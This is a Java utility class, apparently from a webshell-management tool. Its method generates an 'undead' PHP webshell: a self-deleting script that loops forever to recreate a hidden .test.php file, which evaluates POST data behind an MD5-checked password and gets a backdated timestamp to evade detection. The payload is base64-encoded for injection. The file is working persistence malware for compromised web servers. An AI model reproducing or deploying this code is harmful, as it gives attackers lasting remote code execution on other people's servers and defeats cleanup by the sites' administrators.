package utils;

import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.Base64;
import java.util.Random;

import ui.SiteManagerPanel;

public class undeadHelper {

    public static String getMD5(String input) {
   
        try {
   
            MessageDigest md = MessageDigest.getInstance("MD5");
            byte[] messageDigest = md.digest(input.getBytes());

            StringBuilder sb = new StringBuilder();
            for (byte b : messageDigest) {
   
                sb.append(String.format("%02x", b));
            }
            return sb.toString();
        } catch (NoSuchAlgorithmException e) {
   
            throw new RuntimeException(e);
        }
    }
    private static String randomString(int length) {
        String str = "abcdefghijklmnopqrstuvwxyz0123456789";
        Random random = new Random();
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < length; i++) {
            sb.append(str.charAt(random.nextInt(str.length())));
        }
        return sb.toString();
    }
    public static void uplodaUndeadByPHPEval(String url,String groupName) {
        String randomString = randomString(10);
        String md5 = getMD5(randomString);
        String code = "<?php"+
    "ignore_user_abort(true);" +
    "set_time_limit(0);" +
    "unlink(__FILE__);" +
    "$file = '.test.php';" +
    "$code = '<?php if(md5($_GET[\"pass\"])==\""+md5+"\"){@eval($_POST[\"test\"]);} ?>';" +
    "while (1){" +
    "file_put_contents($file,$code);" +
    "system('touch -m -d \"2018-12-01 09:10:12\" .test.php');" +
    "usleep(5000);" +
    "}" +
    "?>";
        String base64Code = Base64.getEncoder().encodeToString(code.getBytes());
        String payload = "file_put_contents($file, base64_decode('"+base64Code+"'));";
        
        SiteManagerPanel.appendLog(payload);
        SiteManagerPanel.showLogPanel();
    }
    public static void main(String[] args) {
        System.out.println(getMD5("123456"));
    }
}
